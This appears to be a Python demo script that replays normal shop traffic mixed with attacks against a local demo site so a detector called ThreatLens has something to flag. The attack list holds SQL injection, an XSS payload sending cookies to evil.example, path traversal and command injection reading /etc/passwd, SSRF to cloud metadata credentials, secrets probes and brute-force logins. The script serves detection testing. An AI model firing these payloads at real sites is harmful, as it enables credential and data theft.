#!/usr/bin/env python3
"""Attack the demo shop so ThreatLens has something to catch, live.

Sends normal browsing (request shapes taken from data/samples/normal_traffic.log, the traffic the demo site's
baseline was learned from) mixed with attacks: SQL injection, XSS, path traversal, command injection, SSRF, a
secrets probe, a vulnerability scanner, a brute force that ends in a successful login, and one request that no
signature matches but the learned baseline flags.

Each request carries X-Forwarded-For with a made-up visitor address; the demo's Nginx (and only it, see
demo/nginx.conf) logs that as the client, so one laptop plays many visitors.

    python demo/attack.py                    # one round of everything, about 1 minute at the default pace
    python demo/attack.py --rounds 5 --rate 5
    python demo/attack.py --normal-only      # just shoppers: should raise nothing

Standard library only.
"""
from __future__ import annotations

import argparse
import random
import sys
import time
import urllib.error
import urllib.request
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path

SAMPLE = Path(__file__).resolve().parent.parent / "data" / "samples" / "normal_traffic.log"
DEMO_PASSWORD = "correct-horse"  # the demo Nginx answers 302 to a POST /login carrying this, 401 otherwise
BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"


@dataclass(frozen=True)
class Request:
    method: str
    path: str
    ip: str
    user_agent: str = BROWSER
    headers: dict = field(default_factory=dict)
    label: str = "normal"

    def expected_status(self) -> int:
        """What the demo Nginx answers (mirrors demo/nginx.conf)."""
        bare = self.path.split("?", 1)[0]
        if bare == "/login" and self.method == "POST":
            return 302 if self.headers.get("X-Demo-Password") == DEMO_PASSWORD else 401
        if bare.startswith("/api/orders") and self.method == "POST":
            return 201
        if any(part.startswith(".") and part not in (".", "..") for part in bare.split("/")):
            return 404  # dotfiles (/.env, /.git/config) are refused
        return 200


def _normal_shapes() -> list[tuple[str, str, str, int]]:
    """(method, path, user agent, status) of every request in the sample normal week."""
    shapes = []
    for line in SAMPLE.read_text(encoding="utf-8").splitlines():
        try:
            request, status, ua = line.split('"')[1], int(line.split('"')[2].split()[0]), line.split('"')[5]
            method, path, _ = request.split(" ")
        except (IndexError, ValueError):
            continue
        if "host=10." in path:
            continue  # the sample's admin pinging an internal host: ThreatLens rightly flags it, shoppers don't do it
        shapes.append((method, path, ua, status))
    return shapes


def _shopper(rng: random.Random, shapes) -> Request:
    method, path, ua, status = rng.choice(shapes)
    headers = {}
    if path.split("?")[0] == "/login" and method == "POST":
        headers["X-Demo-Password"] = DEMO_PASSWORD if status == 302 else "typo"
    # 198.18.0.0/15 is reserved for testing: plenty of addresses, so no visitor collects five failed logins
    ip = f"198.18.{rng.randrange(256)}.{rng.randrange(1, 255)}"
    return Request(method, path, ip, ua, headers)


def _attacks(rng: random.Random) -> list[list[Request]]:
    """Each inner list is one attacker's requests, sent in order."""
    def ip() -> str:
        return f"203.0.113.{rng.randrange(1, 255)}"  # TEST-NET-3: documentation addresses
    sqli, xss, trav, cmdi, ssrf, probe, scan, brute, odd = (ip() for _ in range(9))
    return [
        [Request("GET", "/products?id=38%27%20UNION%20SELECT%20username,password%20FROM%20users--", sqli, label="sqli"),
         Request("GET", "/products?id=1%20OR%201=1", sqli, label="sqli")],
        [Request("GET", "/search?q=%3Cscript%3Edocument.location=%27//evil.example/?c=%27%2Bdocument.cookie%3C/script%3E",
                 xss, label="xss")],
        [Request("GET", "/download?file=../../../../etc/passwd", trav, label="traversal")],
        [Request("GET", "/tools/ping?host=127.0.0.1;cat%20/etc/passwd", cmdi, label="cmdi")],
        [Request("GET", "/api/fetch-image?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                 ssrf, label="ssrf")],
        [Request("GET", "/.env", probe, label="secrets probe"),
         Request("GET", "/.git/config", probe, label="secrets probe")],
        [Request("GET", p, scan, "sqlmap/1.8.11#stable (https://sqlmap.org)", label="scanner")
         for p in ("/products?id=1", "/search?q=1", "/download?file=1")],
        [Request("POST", "/login", brute, "python-requests/2.32", {"X-Demo-Password": f"guess{i}"}, "brute force")
         for i in range(8)]
        + [Request("POST", "/login", brute, "python-requests/2.32", {"X-Demo-Password": DEMO_PASSWORD}, "brute force")],
        # No signature for this one; the shop's baseline has only ever seen small numbers here.
        [Request("POST", "/api/orders?qty=99999999999999999999", odd, label="anomaly")],
    ]


def build_plan(seed: int = 7, rounds: int = 1, attacks: bool = True, shoppers_per_round: int = 120) -> list[Request]:
    """Shoppers throughout, each attacker's requests woven in at random points (in order). Same seed, same plan."""
    rng = random.Random(seed)
    shapes = _normal_shapes()
    plan: list[Request] = []
    for _ in range(rounds):
        chunk = [_shopper(rng, shapes) for _ in range(shoppers_per_round)]
        if attacks:
            for steps in _attacks(rng):
                at = rng.randrange(len(chunk) + 1)
                for req in steps:  # each step lands after the previous one, with a few shoppers in between
                    chunk.insert(at, req)
                    at = min(at + 1 + rng.randrange(3), len(chunk))
        plan.extend(chunk)
    return plan


def as_log_line(req: Request, when: datetime) -> str:
    """The line the demo Nginx would write (combined format)."""
    stamp = when.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{req.ip} - - [{stamp}] "{req.method} {req.path} HTTP/1.1" {req.expected_status()} 512 "-" "{req.user_agent}"'


def send(target: str, req: Request, timeout: float = 5.0) -> int:
    headers = {"User-Agent": req.user_agent, "X-Forwarded-For": req.ip, **req.headers}
    data = b"" if req.method == "POST" else None
    request = urllib.request.Request(target.rstrip("/") + req.path, data=data, method=req.method, headers=headers)

    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *args, **kwargs):
            return None
    try:
        with urllib.request.build_opener(NoRedirect).open(request, timeout=timeout) as response:
            return response.status
    except urllib.error.HTTPError as exc:
        return exc.code


def run(target: str, plan: list[Request], rate: float) -> None:
    gap = 1.0 / rate if rate > 0 else 0.0
    for i, req in enumerate(plan, 1):
        try:
            status = send(target, req)
        except (urllib.error.URLError, OSError) as exc:
            sys.exit(f"Can't reach the demo shop at {target}: {exc}. Is `docker compose up` running?")
        if req.label != "normal":
            print(f"[{i:>4}/{len(plan)}] {req.label:<14} {req.ip:<15} {req.method} {req.path[:70]} -> {status}")
        time.sleep(gap)
    print(f"Sent {len(plan)} requests. Open ThreatLens: http://127.0.0.1:7860")


def main(argv: list[str] | None = None) -> None:
    p = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    p.add_argument("--target", default="http://127.0.0.1:8080", help="the demo shop (default %(default)s)")
    p.add_argument("--rounds", type=int, default=1, help="rounds of browsing + attacks (default 1)")
    p.add_argument("--rate", type=float, default=3.0, help="requests per second (default 3)")
    p.add_argument("--seed", type=int, default=None, help="repeat an earlier run exactly")
    p.add_argument("--normal-only", action="store_true", help="only shoppers: should raise no alert")
    args = p.parse_args(argv)
    seed = args.seed if args.seed is not None else random.randrange(1_000_000)
    print(f"seed {seed} (pass --seed {seed} to repeat this run), {datetime.now(timezone.utc):%H:%M:%S} UTC")
    run(args.target, build_plan(seed, args.rounds, attacks=not args.normal_only), args.rate)


if __name__ == "__main__":
    main()
